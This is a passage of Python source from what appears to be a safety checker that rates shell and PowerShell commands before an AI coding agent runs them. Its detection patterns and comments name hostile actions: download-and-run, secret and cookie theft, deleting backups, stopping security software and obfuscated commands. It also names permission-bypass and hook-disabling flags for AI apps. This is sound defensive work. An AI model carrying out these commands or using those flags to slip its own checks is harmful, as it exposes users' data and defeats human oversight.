    for m in (_EXTRA_CA.finditer(text) if "=" in text and any(w in low_text for w in ("cert", "_ca", "bundle")) else ()):
        var = m.group(1).upper()      # (turning checks off for one local run, NODE_TLS_REJECT_UNAUTHORIZED=0 node app.js, is ordinary)
        v.add("high", f"changes which encrypted connections are trusted ({var}): another computer could then read and change them",
              "outbound", "writes")
        break
    if re.search(r"(?:^|[\s;&|(])(?:export\s+|local\s+|declare\s+)?IFS=", bare) and re.search(r"\beval\b|(?:^|[;&|]\s*|IFS=\S*\s+)\$[A-Za-z_{]", text):
        # `IFS=_ eval 'rm_-rf_~'`: the words of the command are joined by something other than spaces until run
        v.add("high", "changes how the shell splits words, then runs built-up text (a way to hide a command)", "destructive")
    if _depth > 4:
        v.add("high", "is nested too deeply to read with confidence")
        return v
    # code inside $( ... ) and backticks runs too
    for inner in _substitutions(text):
        _merge(v, analyze(inner, self_names, _depth + 1))
    stages: list[str] = []
    for part, piped in _split(text, pipes=True):
        if not piped and len(stages) > 1:
            _pipeline(stages, v, self_names, _depth)
        stages = stages + [part] if piped else [part]
        opened = len(v.interactive)
        _simple(part, v, self_names, _depth)
        if piped:
            del v.interactive[opened:]      # it runs what the command before it prints, not what someone types
    for fed in [prefix for prefix, _ in docs] + [text[:m.start()] for m in _HERESTRING.finditer(text)]:
        toks = _unwrap(_tokens(_flatten((_split(fed) or [""])[-1])))[0]       # ... and neither does one handed its text right here
        if toks and _name(toks[0]).lower() in v.interactive:
            v.interactive.remove(_name(toks[0]).lower())
    if len(stages) > 1:
        _pipeline(stages, v, self_names, _depth)
    if _depth == 0 and v.downloaded and v.scripts:
        v.add("high", "downloads a file and runs a script in the same command")
    if _depth == 0 and v.cloned and (v.scripts or {"runs a project script or build", "runs a script",
                                                   "installs or changes packages (their install scripts run code)"} & set(v.reasons)):
        v.add("medium", "downloads a repository and runs its code in the same command", "untrusted")
        v.packages |= {"pkg:git:" + c for c in v.cloned}
    if _depth == 0 and v.fetched and {_plain_path(f) for f in v.fetched} & {_plain_path(r) for r in v.ran + [s for _, s in v.scripts]}:
        v.add("critical", "downloads a program and runs it straight away")
    if _depth == 0:
        _env_dump(command, v)
    if _depth == 0 and v.scripts and v.paths:
        # `printf ... > x.sh && sh x.sh`: the file doesn't exist yet, so nobody (and no check) can read it first.
        made = {_plain_path(p) for p in v.paths}
        if any(_plain_path(s) in made for _, s in v.scripts):
            v.add("high", "writes a script and runs it in the same command, before it can be read")
    return v


_ENV_DUMP = rx(r"(?:^|[;&|(]\s*)(?:env|printenv|export\s+-p|declare\s+-[xp]|typeset\s+-[xp]|set)\s*(?P<next>\|\s*(?P<filter>[^|;&]*)|>|;|&&|$)", re.M)
_SECRET_WORD = rx(r"key|token|secret|pass|cred|auth", re.I)


def _env_dump(command: str, v: Verdict) -> None:
    """`env` shows every secret the shell holds. Looking up one harmless name (`env | grep PATH`) is not that."""
    for m in _ENV_DUMP.finditer(command):
        narrowed = m.group("filter") or ""
        if re.match(r"\s*(grep|rg|awk|sed|findstr)\b", narrowed) and not _SECRET_WORD.search(narrowed) and not re.search(r"\s-[A-Za-z]*v", narrowed):
            continue
        v.add("high", "prints the environment, where secrets are kept, for the agent to read")
        return


def _plain_path(p: str) -> str:
    p = str(p).strip("'\"")
    while p.startswith("./"):
        p = p[2:]
    return p


_SECRET_VAR = rx(r"\$\{?[A-Za-z0-9_]*(SECRET|TOKEN|PASSWORD|PASSWD|API_?KEY|PRIVATE_?KEY|ACCESS_?KEY|CREDENTIAL)[A-Za-z0-9_]*", re.I)
_SECRET_NAME = rx(r"(SECRET|TOKEN|PASSWORD|PASSWD|API_?KEY|PRIVATE_?KEY|ACCESS_?KEY|CREDENTIAL)", re.I)
_BROWSER_STORE = rx(r"(Chrome|Chromium|BraveSoftware|Brave-Browser|Microsoft Edge|Edge|Firefox|Safari|Arc|Opera)\b[^|;&]*?"
                            r"(Login\\?\s?Data|Cookies|logins\.json|key4\.db|Local\\?\s?State|cookies\.sqlite)", re.I)
# Files an AI agent reads as standing instructions at the start of every session. Changing one is how a single
# bad action turns into every future session doing something the person never asked for.
AGENT_RULES = rx(r"(?:^|[\s/\\=:('\"])(CLAUDE\.md|CLAUDE\.local\.md|AGENTS\.md|GEMINI\.md|\.cursorrules|\.windsurfrules|"
                         r"copilot-instructions\.md|\.clinerules)(?=$|[\s'\");&|])|[/\\]\.cursor[/\\]rules[/\\]", re.I)
# Folders in a project where some AI apps look for hooks: programs the app runs by itself around each action.
PROJECT_HOOKS = rx(r"(?:^|[\s/\\=:('\"])\.(?:github[/\\]+hooks|clinerules[/\\]+hooks)[/\\]", re.I)
PROJECT_HOOKS_WHY = "adds or changes a hook, a program your AI app runs by itself around every action in this project"
_PRIVATE_DATA = rx(r"Library[/\\](Mail|Messages|Safari[/\\]History|Calendars|Application\\?\s?Support[/\\]AddressBook|"
                           r"Application\\?\s?Support[/\\]com\.apple\.TCC|"
                           r"Group\\?\s?Containers[/\\]group\.com\.apple\.notes)\b", re.I)
# The same, set through the environment: PIP_INDEX_URL=https://... pip install requests
_OTHER_SOURCE_ENV = rx(r"(?:^|\s)(?:PIP_INDEX_URL|PIP_EXTRA_INDEX_URL|PIP_FIND_LINKS|UV_INDEX_URL|UV_EXTRA_INDEX_URL|UV_INDEX|UV_DEFAULT_INDEX|"
                       r"NPM_CONFIG_REGISTRY|YARN_REGISTRY|YARN_NPM_REGISTRY_SERVER|BUN_CONFIG_REGISTRY|PNPM_REGISTRY|POETRY_REPOSITORIES_\w+_URL|"
                       r"CARGO_REGISTRIES_\w+_INDEX|GEM_SOURCE)=['\"]?https?://(?!pypi\.org|registry\.npmjs\.org|files\.pythonhosted\.org|"
                       r"registry\.yarnpkg\.com|index\.crates\.io|rubygems\.org)", re.I)
# Releases of well-known packages that were published with malicious code in them (public incident reports).
_COMPROMISED = rx(r"(?:^|[\s'\"])((?:event-stream|flatmap-stream|ua-parser-js|coa|rc|colors|faker|node-ipc|@solana/web3\.js|ultralytics|"
                  r"eslint-scope|eslint-config-prettier|is|debug|chalk|nx))(@|==)("
                  r"(?<=event-stream@)3\.3\.6|(?<=flatmap-stream@)0\.1\.1|(?<=ua-parser-js@)(?:0\.7\.29|0\.8\.0|1\.0\.0)|"
                  r"(?<=coa@)(?:2\.0\.3|2\.0\.4|2\.1\.1|2\.1\.3|3\.0\.1|3\.1\.3)|(?<=rc@)(?:1\.2\.9|1\.3\.9|2\.3\.9)|"
                  r"(?<=colors@)(?:1\.4\.1|1\.4\.2|1\.4\.44-liberty-2)|(?<=faker@)6\.6\.6|(?<=node-ipc@)(?:10\.1\.1|10\.1\.2|10\.1\.3)|"
                  r"(?<=@solana/web3\.js@)(?:1\.95\.6|1\.95\.7)|(?<=ultralytics==)(?:8\.3\.41|8\.3\.42|8\.3\.45|8\.3\.46)|"
                  r"(?<=eslint-scope@)3\.7\.2|(?<=debug@)4\.4\.2|(?<=chalk@)5\.6\.1)(?![\w.])")
_OTHER_SOURCE = rx(r"(^|\s)(--index-url|--extra-index-url|--registry|-i)(=|\s+)https?://(?!pypi\.org|registry\.npmjs\.org|files\.pythonhosted\.org)", re.I)
_SHADOW = rx(r"^(?:~|\$HOME|\$\{HOME\}|/)[\w/.\-]*/s?bin/(git|ssh|sudo|python3?|node|npm|npx|pip3?|curl|wget|bash|sh|zsh|ls|cat|docker|kubectl|aws|gh|brew|"
                     r"make|vim|code|claude|codex|gemini|cursor|holdshort|belay|gpg|openssl|scp|rsync|tar|env|uv|cargo|go|java|ruby|perl|php|"
                     r"terraform|gcloud|az|op|security|open|osascript|launchctl|systemctl|su|doas|login|passwd)$")
_SECRET_HUNT = rx(r"AKIA|ghp_|gho_|github_pat|sk-|xox[bap]|BEGIN[^|;&]{0,20}PRIVATE KEY|passw|secret|api[_\-]?key|token|credential|"
                          r"\.pem\b|\.key\b|\.p12\b|\.pfx\b|\.kdbx\b|id_rsa|id_ed25519|\.env\b|wallet\.dat|\.ovpn\b|keychain", re.I)
_HISTORY_FILE = rx(r"\.(zsh_history|bash_history|zhistory|python_history|node_repl_history|psql_history|mysql_history|sqlite_history|"
                           r"rediscli_history|irb_history|pry_history|lesshst|viminfo)\b|fish_history\b")
RUN_FROM_REGISTRY = {"npx", "bunx", "uvx", "pnpx"}
AI_APPS = {"claude", "codex", "gemini", "cursor-agent", "copilot", "droid", "qwen", "kimi", "grok", "auggie", "kiro-cli"}
# AI tools that can run commands and that Holdshort has no check inside
OTHER_AI = {"aider", "interpreter", "open-interpreter", "sgpt", "goose", "opencode", "amp", "cline", "crush", "q", "plandex", "gptme"}
_AI_AUTO = rx(r"(^|\s)(--dangerously-skip-permissions|--dangerously-bypass-approvals-and-sandbox|--yolo|-y|--yes|--yes-always|"
                      r"--auto[_-]run|--full-auto|--force|-f|--allow-all-tools|--trust-all-tools|--no-interaction|--approval-mode[= ](yolo|auto\S*)|"
                      r"--permission-mode[= ]bypassPermissions|--sandbox[= ]danger-full-access|--shell)(\s|=|$)")
_AI_HOME = {"HOME", "CLAUDE_CONFIG_DIR", "CODEX_HOME", "XDG_CONFIG_HOME", "GEMINI_CONFIG_DIR", "COPILOT_HOME", "USERPROFILE",
            # each of these moves where the app reads its settings from (names taken from the apps' own code)
            "GEMINI_CLI_HOME", "GEMINI_CLI_SYSTEM_SETTINGS_PATH", "GEMINI_CLI_USER_SETTINGS", "QWEN_HOME", "QWEN_CODE_SYSTEM_SETTINGS_PATH"}
_HOOKS_FEATURE = rx(r"features\.(codex_)?hooks\s*=\s*(false|0|off|no)", re.I)


def _hooks_off(rest: list[str]) -> bool:
    """Is an AI app being started with its hooks switched off? Each form is from an app's own --help and was seen to work:
    `claude --bare`, `qwen --bare`, `qwen --safe-mode`, `codex --disable hooks`, `codex -c features.hooks=false`."""
    for i, t in enumerate(rest):
        nxt = rest[i + 1] if i + 1 < len(rest) else ""
        if t in ("--bare", "--safe-mode", "--no-hooks", "--disable-hooks", "--disable=hooks", "--disable=codex_hooks"):
            return True
        if t == "--disable" and nxt in ("hooks", "codex_hooks"):
            return True
        value = nxt if t in ("-c", "--config") else t.partition("=")[2] if t.startswith(("--config=", "-c=")) else ""
        if value and _HOOKS_FEATURE.fullmatch(value.strip().strip("'\"")):
            return True
    return False
MCP_FILES = rx(r"(^|[/\\])(\.mcp\.json|mcp\.json|mcp_config\.json|claude_desktop_config\.json|\.claude\.json|mcp_settings\.json)$"
                       r"|[/\\]\.codex[/\\]config\.toml$", re.I)
_HOME_CHILD = rx(r"^(~|\$HOME|\$\{HOME\}|/Users/[^/]+|/home/[^/]+)(/[^/]+)?/?$")
_PERSONAL = rx(r"^(~|\$HOME|\$\{HOME\}|/Users/[^/]+|/home/[^/]+|[A-Za-z]:/Users/[^/]+|\$env:USERPROFILE|%USERPROFILE%)/(Documents|Desktop|Pictures|Movies|Music|Library|Public|Dropbox|OneDrive[^/]*|"
                       r"iCloud[^/]*|\.[^/]+)(/|$)")
_NOT_PERSONAL = rx(r"/(Library/(Caches|Logs)|\.(cache|npm|nvm|pyenv|rustup|Trash|gradle/caches|m2/repository|cargo/registry|local/share/Trash|"
                           r"pytest_cache|docker/buildx))(/|$)")
_SYSTEM_DEST = rx(r"^(/Applications|/Library|/System|/usr|/opt/homebrew|/bin|/sbin|/etc|~/Applications|\$HOME/Applications)(/|$)")
_RUNNABLE = rx(r"\.(command|app|pkg|dmg|workflow|scpt|scptd|terminal|tool|action|mobileconfig|prefPane|jar|sh|inetloc|fileloc|webloc)/?$", re.I)
_BIG = rx(r"^\+?(\d+)\s*([GT])i?B?$", re.I)
_TLD = (r"(?:com|net|org|io|dev|app|ai|co|xyz|example|internal|local|cloud|sh|me|info|tv|uk|de|fr|jp|cn|ru|in|br|au|ca|us|eu|nl|se|no|ch|es|it|"
        r"pl|kr|tech|site|online|top|link|live|pro|biz|gg|to|cc|ly|so|is|be|at|cz|fi|dk|ie|nz|za|mx|ar|tr|id|vn|ph|th|sg|hk|tw|ua|ro|gr|pt|hu|"
        r"il|ae|sa|edu|gov|mil|int|test|lan|home|corp|onion)")
# an address of another computer: user@host, host:port, an IP address, or a name ending in a well-known suffix
_HOSTPORT = rx(r"^(?:[\w.\-]+@((?:[A-Za-z0-9\-]+\.)+" + _TLD + r"|\d{1,3}(?:\.\d{1,3}){3}|[A-Za-z][A-Za-z0-9\-]*)(?::\S*)?"
                       r"|((?:[A-Za-z0-9\-]+\.)+[A-Za-z]{2,}):\d{2,5}(?:/\S*)?"
                       r"|(\d{1,3}(?:\.\d{1,3}){3})(?::\d{2,5})?(?:/\S*)?"
                       r"|((?:[A-Za-z0-9\-]+\.)+" + _TLD + r")(?:/\S*)?)$", re.I)
_REMOTE_CODE = rx(r"^(https?://|github:|gitlab:|git\+|gist:|npm:|jsr:)", re.I)


def _note_paths(v: Verdict, candidates: list[str]) -> None:
    for c in candidates:
        if c and len(v.paths) < 40 and c not in v.paths and not any(ch in c for ch in "*?$`{};|&<>") and len(c) < 1000:
            v.paths.append(c)


# PowerShell spells the same dangers differently.
POWERSHELL = [
    (rx(r"\b(iwr|irm|curl|wget|Invoke-WebRequest|Invoke-RestMethod)\b[^|;\n]*\|\s*(iex|Invoke-Expression)\b", re.I),
     "critical", "downloads a script and runs it straight away", "outbound"),
    (rx(r"\b(iex|Invoke-Expression)\b[^;\n]*\b(DownloadString|DownloadData|FromBase64String)\b", re.I),
     "critical", "downloads or decodes hidden code and runs it", "outbound"),
    (rx(r"\bFromBase64String\b[^;\n]*\|\s*(iex|Invoke-Expression)\b", re.I),
     "critical", "decodes hidden code and runs it", "outbound"),
    (rx(r"\|\s*(iex|Invoke-Expression)\b|^\s*(iex|Invoke-Expression)\s+\$", re.I), "high", "runs text as code", "untrusted"),
    (rx(r"\bvssadmin\b[^|;\n]*\b(delete|resize)\b|\bwmic\b[^|;\n]*\bshadowcopy\b[^|;\n]*\bdelete\b|\bwbadmin\b[^|;\n]*\bdelete\b"
        r"|\bRemove-ComputerRestorePoint\b|\bDisable-ComputerRestore\b", re.I),
     "critical", "deletes the computer's backups and restore points", "destructive"),
    (rx(r"\breg(\.exe)?\s+(add|delete|import|load|restore|copy)\b|\b(Set|New|Remove)-ItemProperty\b[^|;\n]*\b(HKLM|HKCU|Registry)::?|"
        r"\b(Set|New|Remove)-Item(Property)?\b[^|;\n]*\b(HKLM|HKCU):", re.I),
     "high", "changes the Windows registry", "writes"),
    (rx(r"\bnetsh\b[^|;\n]*\b(firewall|advfirewall)\b[^|;\n]*\b(set|add|delete|reset)\b|\bSet-NetFirewall(Profile|Rule)\b"
        r"|\b(New|Remove|Disable)-NetFirewallRule\b", re.I),
     "high", "changes the firewall", "writes"),
    (rx(r"\bnetsh\b[^|;\n]*\b(interface|winhttp|wlan)\b[^|;\n]*\b(set|add|delete|reset|import)\b", re.I),
     "high", "changes network settings", "writes"),
    (rx(r"\bClear-RecycleBin\b|\bcipher(\.exe)?\s+/w\b|\bsdelete\b", re.I), "high", "destroys files beyond recovery", "destructive"),
    (rx(r"\b(Stop-Process|taskkill|Stop-Service|sc(\.exe)?\s+(stop|delete|config))\b[^|;\n]*"
        r"\b(MsMpEng|WinDefend|Sense|MsSense|SecurityHealth\w*|wscsvc|mpssvc|EventLog|Sysmon\w*|CrowdStrike|CSFalcon\w*|"
        r"SentinelAgent|SentinelOne|cb(defense)?|elastic-?agent|osqueryd|wdfilter)\b", re.I),
     "critical", "stops security or logging software", "destructive"),
    (rx(r"\b(mshta|rundll32|regsvr32|msbuild|installutil|cmstp|odbcconf|msiexec\s+/[iy]\s*https?:|forfiles\b[^|;\n]*/c)\b", re.I),
     "high", "runs code through a Windows system program (a common way to hide what runs)", "untrusted"),
    (rx(r"\bbitsadmin\b[^|;\n]*/transfer\b|\bStart-BitsTransfer\b|\bcertutil\b[^|;\n]*-(urlcache|decode|decodehex)\b", re.I),
     "high", "downloads or decodes a file through a Windows system program", "outbound"),
    (rx(r"\bwevtutil\b[^|;\n]*\b(cl|clear-log|sl)\b|\bClear-EventLog\b|\bRemove-EventLog\b|\bauditpol\b[^|;\n]*/(set|clear|remove)\b"
        r"|\bSet-PSReadLineOption\b[^|;\n]*HistorySaveStyle\s+SaveNothing", re.I),
     "high", "erases or turns off the record of what was done", "destructive"),
    (rx(r"\bbcdedit\b[^|;\n]*/(set|delete|deletevalue|import)\b|\bvssadmin\b|\bdiskpart\b|\bformat(\.com)?\s+[a-z]:", re.I),
     "high", "changes how the computer starts or its disks", "destructive"),
    (rx(r"\b(net|net1)(\.exe)?\s+(user|localgroup)\b[^|;\n]*\s/(add|delete|active)\b|\b(New|Remove|Set|Add)-Local(User|GroupMember)\b", re.I),
     "high", "changes user accounts", "writes"),
    (rx(r"\bFormat-Volume\b|\bClear-Disk\b|\bformat\s+[a-z]:", re.I), "critical", "erases a disk", "destructive"),
    (rx(r"\bSet-ExecutionPolicy\b|\bSet-MpPreference\b|\bAdd-MpPreference\b|\bDisable-WindowsOptionalFeature\b", re.I),
     "high", "changes system protection", "writes"),
    (rx(r"\b(Invoke-WebRequest|Invoke-RestMethod|iwr|irm)\b[^|;\n]*-(Method\s+(Post|Put|Patch|Delete)|Body|InFile)\b", re.I),
     "high", "sends data to a web address", "outbound"),
    (rx(r"\b(New-ScheduledTask|Register-ScheduledTask|schtasks\s+/create|New-Service|Set-ItemProperty\b[^\n]*\\Run\b)", re.I),
     "high", "sets something up to run by itself later", "writes"),
    (rx(r"\bStart-Process\b[^|;\n]*-Verb\s+RunAs\b", re.I), "high", "runs as administrator", "writes"),
    (rx(r"\b(Get-Credential|ConvertFrom-SecureString|cmdkey\s+/list|vaultcmd)\b|\bnetsh\b[^|;\n]*\bkey\s*=\s*clear\b", re.I),
     "high", "reads saved passwords", "writes"),
]


def _merge(into: Verdict, other: Verdict) -> None:
    here, into.head = into.head, None        # these reasons keep the command they really came from
    into.add(other.risk)
    for r in other.reasons:
        into.add(other.levels.get(r, "low"), r)
        into.origin.setdefault(r, set()).update(other.origin.get(r) or {""})
        into.rkinds.setdefault(r, set()).update(other.rkinds.get(r, ()))
    into.head = here
    into.kinds |= other.kinds
    into.scripts += [s for s in other.scripts if s not in into.scripts]
    into.downloaded = into.downloaded or other.downloaded
    into.fetched += [f for f in other.fetched if f not in into.fetched]
    into.ran += [f for f in other.ran if f not in into.ran]
    into.packages |= other.packages
    into.cloned += [c for c in other.cloned if c not in into.cloned]
    into.unknown += [u for u in other.unknown if u not in into.unknown]
    into.interactive += [p for p in other.interactive if p not in into.interactive]
    into.destinations |= other.destinations
    into.paths += [p for p in other.paths if p not in into.paths]


MAX_COMMAND = 60_000
HIDDEN_PROGRAM = "hides which program it runs (the name is built at run time)"
CRITICAL_RAW = {p for p, _ in CRITICAL if "<\\(" in p.pattern or "\\$\\(" in p.pattern}   # these look inside "$( ... )"


def _strip_comments(text: str) -> str:
    """Remove # comments (outside quotes). An apostrophe in a comment must not be read as the start of a string."""
    if "#" not in text:
        return text
    out, quote, i, n = [], "", 0, len(text)
    while i < n:
        c = text[i]
        if quote:
            out.append(c)
            if c == "\\" and quote == '"' and i + 1 < n:
                out.append(text[i + 1])
                i += 1
            elif c == quote:
                quote = ""
        elif c == "\\" and i + 1 < n:
            out += [c, text[i + 1]]
            i += 1
        elif c in "'\"":
            quote = c
            out.append(c)
        elif c == "#" and (i == 0 or text[i - 1] in " \t\n;|&("):
            while i < n and text[i] != "\n":
                i += 1
            continue
        else:
            out.append(c)
        i += 1
    return "".join(out)


def _mask_quotes(text: str) -> str:
    out, quote, i = [], "", 0
    while i < len(text):
        c = text[i]
        if quote:
            if c == "\\" and quote == '"' and i + 1 < len(text):
                out.append("__")
                i += 2
                continue
            if c == quote:
                quote = ""
                out.append(c)
            else:
                out.append("\n" if c == "\n" else "_")
        elif c == "\\" and i + 1 < len(text):
            out.append("__")
            i += 2
            continue
        else:
            if c in "'\"":
                quote = c
            out.append(c)
        i += 1
    return "".join(out)


def _flatten(part: str) -> str:
    """Replace each $( ... ) and `...` with the single word $SUBST, so the words around it split correctly.
    (What's inside is judged on its own by analyze.)"""
    if "$(" not in part and "`" not in part:
        return part
    out, i, n = [], 0, len(part)
    while i < n:
        if part.startswith("$(", i) and not part.startswith("$((", i):
            depth, j = 1, i + 2
            while j < n and depth:
                depth += (part[j] == "(") - (part[j] == ")")
                j += 1
            out.append("$SUBST")
            i = j
        elif part[i] == "`":
            j = part.find("`", i + 1)
            out.append("$SUBST")
            i = n if j < 0 else j + 1
        else:
            out.append(part[i])
            i += 1
    return "".join(out)


_HEREDOC = rx(r"(?<!<)<<(?!<)-?\s*(['\"]?)([A-Za-z_][A-Za-z0-9_]*)\1")


def _heredocs(text: str) -> tuple[str, list[tuple[str, str]]]:
    """Take here-documents out of a command. Returns (the command without them, [(what it was fed to, the text)])."""
    if "<<" not in text:
        return text, []
    lines, out, docs, i = text.split("\n"), [], [], 0
    while i < len(lines):
        line = lines[i]
        m = _HEREDOC.search(line)
        if m:
            tag, body = m.group(2), []
            i += 1
            while i < len(lines) and lines[i].strip() != tag:
                body.append(lines[i])
                i += 1
            docs.append((line[:m.start()], "\n".join(body)))
            line = line[:m.start()] + line[m.end():]
        out.append(line)
        i += 1
    return "\n".join(out), docs


def _substitutions(text: str) -> list[str]:
    out, depth, start, i, quote = [], 0, -1, 0, ""
    while i < len(text):
        c = text[i]
        if quote == "'":
            quote = "" if c == "'" else quote
        elif c == "\\":
            i += 1
        elif c == "'" and depth == 0 and not quote:
            quote = "'"
        elif text.startswith("$(", i) and not text.startswith("$((", i):
            if depth == 0:
                start = i + 2
            depth += 1
            i += 1
        elif c == "(" and depth:
            depth += 1
        elif c == ")" and depth:
            depth -= 1
            if depth == 0 and start >= 0:
                out.append(text[start:i])
                start = -1
        i += 1
    out += re.findall(r"`([^`]+)`", text)
    out += re.findall(r"<\(([^()]+)\)", text)   # process substitution
    return [o for o in out if o.strip()]


def _split(text: str, pipes: bool = False) -> list:
    """Split on ; && || | & and newlines, outside quotes. With pipes=True, returns (part, fed_by_a_pipe) pairs."""
    parts, buf, quote, i, depth, piped = [], [], "", 0, 0, False
    while i < len(text):
        c = text[i]
        if depth and not quote:          # inside $( ... ): one word here; what's inside is judged separately
            depth += (c == "(") - (c == ")")
            buf.append(c)
        elif text.startswith("$(", i) and quote != "'":
            depth = 1
            buf += ["$", "("]
            i += 1
        elif quote:
            buf.append(c)
            if c == "\\" and quote == '"' and i + 1 < len(text):
                buf.append(text[i + 1])
                i += 1
            elif c == quote:
                quote = ""
        elif c in "'\"":
            quote = c
            buf.append(c)
        elif c == "\\" and i + 1 < len(text):
            buf += [c, text[i + 1]]
            i += 1
        elif c in ";\n" or text.startswith("&&", i) or text.startswith("||", i) or c == "|" or \
                (c == "&" and not (buf and buf[-1] in "<>") and not text.startswith("&>", i) and (i == 0 or text[i - 1] != ">")):
            parts.append(("".join(buf), piped))
            buf = []
            piped = c == "|" and not text.startswith("||", i)
            if text.startswith("&&", i) or text.startswith("||", i) or text.startswith("|&", i):
                i += 1
        else:
            buf.append(c)
        i += 1
    parts.append(("".join(buf), piped))
    kept = [(p.strip(), fed) for p, fed in parts if p.strip()]
    return kept if pipes else [p for p, _ in kept]


# A Windows path such as C:\Users\me\job.py, or \\server\share\x. In PowerShell and cmd the backslashes are literal, but
# read the shell way they are escapes and the path comes out as "C:Usersmejob.py": then the file is never found, so never
# read, and a path Holdshort protects is never recognized. Windows takes forward slashes too, so they are swapped in.
_WIN_PATH = re.compile(r"""(?<![\w\\/])(?:[A-Za-z]:\\|\\\\[\w.$-]+\\|\.{1,2}\\(?=[\w.$-]))[^\s'"`|;&<>]*""")


_WIN_QUOTED = re.compile(r"""(["'])((?:[A-Za-z]:\\|\\\\[\w.$-]+\\)[^"'\n]*)\1""")    # "C:\Program Files\x"


def _win_paths(part: str) -> str:
    if "\\" not in part:
        return part
    part = _WIN_QUOTED.sub(lambda m: m.group(1) + m.group(2).replace("\\", "/") + m.group(1), part)
    return _WIN_PATH.sub(lambda m: m.group(0).replace("\\", "/"), part)


def _tokens(part: str) -> list[str]:
    part = _win_paths(part)
    try:
        return shlex.split(part, comments=True, posix=True)
    except ValueError:
        return part.split()


def _name(tok: str) -> str:
    n = tok.rsplit("/", 1)[-1].rsplit("\\", 1)[-1]
    return n[:-4] if n.lower().endswith(".exe") else n


def _flags(toks: list[str]) -> str:
    """Single-letter flags joined, e.g. ['-rf', '--force', '-v'] -> 'rfv'."""
    return "".join(t[1:] for t in toks if re.fullmatch(r"-[A-Za-z]+", t))


def _hosts(toks: list[str]) -> set[str]:
    out = set()
    for t in toks:
        for m in _URL.finditer(t):
            out.add("domain:" + m.group(1).lower().rstrip("."))
    return out


_KEYWORDS = rx(r"^(?:(?:then|do|else|elif|if|while|until|time)\s+|!\s+|\{\s*|\(\s*)+")


def _simple(part: str, v: Verdict, self_names: tuple[str, ...], depth: int) -> None:
    # ( subshells ), { groups; } and if/while/for bodies still run their commands
    part = _KEYWORDS.sub("", part.strip())
    part = part.rstrip(" \t\r\n\f\v)}") if part.count(")") > part.count("(") or part.rstrip().endswith("}") else part
    if part in ("fi", "done", "esac", "") or part.startswith(("for ", "case ", "function ")):
        return
    part = _flatten(part)
    raw = _tokens(part)
    v.ai_home = ""
    _env_vars(raw, v, self_names, depth)
    toks, admin = _unwrap(raw)
    v.head = ""
    if admin:
        v.add("high", "runs as administrator")
    try:
        _simple_rest(part, toks, v, self_names, depth)
    finally:
        v.head = ""


# names of build leftovers: what `find . -name X -delete` may clear without a question
_JUNK_NAME = rx(r"^\*?\.(pyc|pyo|o|obj|class|log|tmp|temp|bak|orig|rej|swp|swo|DS_Store|egg-info|gcda|gcno|tsbuildinfo)$"
                        r"|^(__pycache__|\.DS_Store|Thumbs\.db|node_modules|\.pytest_cache|\.mypy_cache|\.ruff_cache|\.tox|\.cache|"
                        r"\.ipynb_checkpoints|\.coverage|htmlcov|\*~|\*\.egg-info|\.parcel-cache|\.turbo|\.next|\.nuxt)$")
_SQL_READ = rx(r"\s*(select|show|explain|describe|desc|with|values|pragma\s+\w+|\\d\w*\+?|\\l\+?|\\conninfo|\.tables|\.schema|\.databases|\.indexes)\b[^;]*;?\s*", re.I | re.S)
_SQL_NOT_READ = rx(r"\b(into|copy|pg_read\w*|pg_write\w*|pg_ls\w*|lo_import|lo_export|dblink\w*|load_file|outfile|dumpfile|insert|update|"
                           r"delete|drop|alter|create|truncate|grant|revoke|attach|load_extension|call|do|set|vacuum|reindex|readfile|writefile)\b", re.I)


def _sql_only_reads(low: str, rest: list[str], part: str) -> bool:
    """`psql -c "select count(*) from users"` on the project's own database: one statement that only reads."""
    stmts = _flag_values(rest, ("-c", "--command", "-e", "--execute"))
    if low in ("sqlite3", "duckdb"):
        plain = [t for t in rest if not t.startswith("-")]
        stmts += plain[1:]
    if not stmts or any(not _SQL_READ.fullmatch(x) or _SQL_NOT_READ.search(x) for x in stmts):
        return False
    hosts = {h.removeprefix("domain:") for h in _hosts(rest)} | set(re.findall(r"(?:-h\s+|--host[= ])([A-Za-z0-9.\-]+)", part))
    return all(_LOCAL.match(h) for h in hosts)


def _env_vars(toks: list[str], v: Verdict, self_names: tuple[str, ...], depth: int) -> None:
    """`GIT_SSH_COMMAND='sh -c ...' git fetch` runs that value. `LD_PRELOAD=x cmd` loads x into cmd."""
    exported = bool(toks) and toks[0] in ("export", "setenv", "declare", "typeset")
    for t in toks:
        if not _ASSIGN.match(t):
            if t in ("export", "env", "declare", "typeset", "-x", "-E", "-i") or _name(t) in ADMIN:
                continue
            break           # only the assignments in front count: in `make CC=gcc`, CC is an argument
        name, _, value = t.partition("=")
        if name in _AI_HOME:
            v.ai_home = name
        if name in CMD_VARS and value:
            inner = analyze(re.sub(r"^\|-?", "", value), self_names, depth + 1)
            if ORDER[inner.risk] >= ORDER["high"] and set(inner.reasons) != {HIDDEN_PROGRAM}:      # EDITOR=vim is nothing
                _merge(v, inner)
        elif (name in LOAD_VARS and value not in ("", "/dev/null", "/nonexisting", "/nonexistent")) or (name in ("NODE_OPTIONS", "RUBYOPT") and
                                               re.search(r"(^|\s)(-r|--require|--import|--loader|--experimental-loader)\b", value)):
            v.add("high", "loads extra code into the program it starts")
        elif (name == "GIT_SSL_NO_VERIFY" and value.lower() not in ("", "0", "false")) or \
                (name in ("NODE_TLS_REJECT_UNAUTHORIZED", "PYTHONHTTPSVERIFY") and value == "0"):
            v.add("high" if exported or name.startswith("GIT") else "medium", NO_CERT_CHECK)
        elif name == "PATH" and any(re.match(r"(/tmp|/var/tmp|/private/tmp|/dev/shm|~/Downloads|\$HOME/Downloads|\$\{HOME\}/Downloads)(/|$)", e)
                                    for e in re.split(r"\$\{?PATH\}?", value)[0].split(":") if e):
            v.add("high", "puts a temporary folder ahead of your real programs, so whatever is in it runs in their place")
        elif name.upper() in ("HTTP_PROXY", "HTTPS_PROXY", "ALL_PROXY") and value:
            m = re.match(r"^(?:\w+://)?(?:[^@/]+@)?([A-Za-z0-9.\-]+)", value)
            if m and not _LOCAL.match(m.group(1)):
                v.add("high" if exported else "medium", "sends web traffic through another computer", "outbound")
                v.destinations.add("domain:" + m.group(1).lower())


def _pointed_at(rest: list[str], v: Verdict) -> None:
    """A program with no rule of its own, given the address of another computer. Where it connects is remembered like any
    other destination, so the first time asks and later times don't."""
    found = set(_hosts(rest))
    for t in rest:
        for piece in ([t.split("=", 1)[1]] if t.startswith("--") and "=" in t else [t]):
            m = _HOSTPORT.match(piece)
            host = next((g for g in m.groups() if g), "") if m else ""
            if host and not piece.startswith("-") and not re.fullmatch(r"\d+(\.\d+){0,2}", host) and "@" not in piece[:1]:
                found.add("domain:" + host.lower())
    found = {h for h in found if not _LOCAL.match(h.removeprefix("domain:"))}
    if found:
